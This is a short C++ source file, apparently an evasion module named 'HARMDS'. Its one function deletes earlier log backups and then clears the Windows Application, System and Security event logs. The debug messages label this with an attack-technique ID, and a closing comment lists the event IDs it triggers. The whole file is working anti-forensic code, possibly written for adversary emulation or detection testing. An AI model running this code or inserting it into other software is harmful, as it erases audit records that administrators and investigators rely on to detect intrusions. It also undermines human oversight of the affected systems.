#include <Windows.h>
#include <winevt.h>
#include <filesystem>
#include <iostream>
#include <string>
#include "evade.h"

#pragma comment(lib, "wevtapi.lib") //for windows function

void eventWipe() {
    LPCWSTR logName1 = L"Application";
    LPCWSTR logName2 = L"System";
    LPCWSTR logName3 = L"Security";

    LPCWSTR backupPath1 =
        L"C:\\Windows\\Temp\\Application_b4_clear.evtx";
    LPCWSTR backupPath2 =
        L"C:\\Windows\\Temp\\System_b4_clear.evtx";
    LPCWSTR backupPath3 =
        L"C:\\Windows\\Temp\\Security_b4_clear.evtx";

    // Delete previous backups
    if (std::filesystem::exists(backupPath1)) {
        if (std::filesystem::remove(backupPath1)) {
            OutputDebugStringW(L"[KD - HARMDS -> logBlocker] Removed a past backup of a log \n");
        }
        else {
            OutputDebugStringW(L"[KD - HARMDS -> logBlocker] Failed to removed a past backup of a log \n");
        }
    }
    if (std::filesystem::exists(backupPath2)) {
        if (std::filesystem::remove(backupPath2)) {
            OutputDebugStringW(L"[KD - HARMDS -> logBlocker] Removed a past backup of a log \n");
        }
    }
    if (std::filesystem::exists(backupPath3)) {
        if (std::filesystem::remove(backupPath3)) {
            OutputDebugStringW(L"[KD - HARMDS -> logBlocker] Removed a past backup of a log \n");
        }
    }


    if (EvtClearLog(NULL, logName1, backupPath1, 0)) {
        OutputDebugStringW(L"[KD - HARMDS -> logBlocker] Successfully cleared Application Log (T1685.005)\n");
    } else {
        OutputDebugStringW(L"[KD - HARMDS -> logBlocker] Failed to clear Application Log\n");
    }

    if (EvtClearLog(NULL, logName2, backupPath2, 0)) {
        OutputDebugStringW(L"[KD - HARMDS -> logBlocker] Successfully cleared System Log (T1685.005)\n");
    } else {
        OutputDebugStringW(L"[KD - HARMDS -> logBlocker] Failed to clear System Log\n");
    }

    if (EvtClearLog(NULL, logName3, backupPath3, 0)) {
        OutputDebugStringW(L"[KD - HARMDS -> logBlocker] Successfully cleared Security Log (T1685.005)\n");
    } else {
        OutputDebugStringW(L"[KD - HARMDS -> logBlocker] Failed to clear Security Log\n");
    }
    return;
}

// fyi this script will generate event IDs 104 and 1102.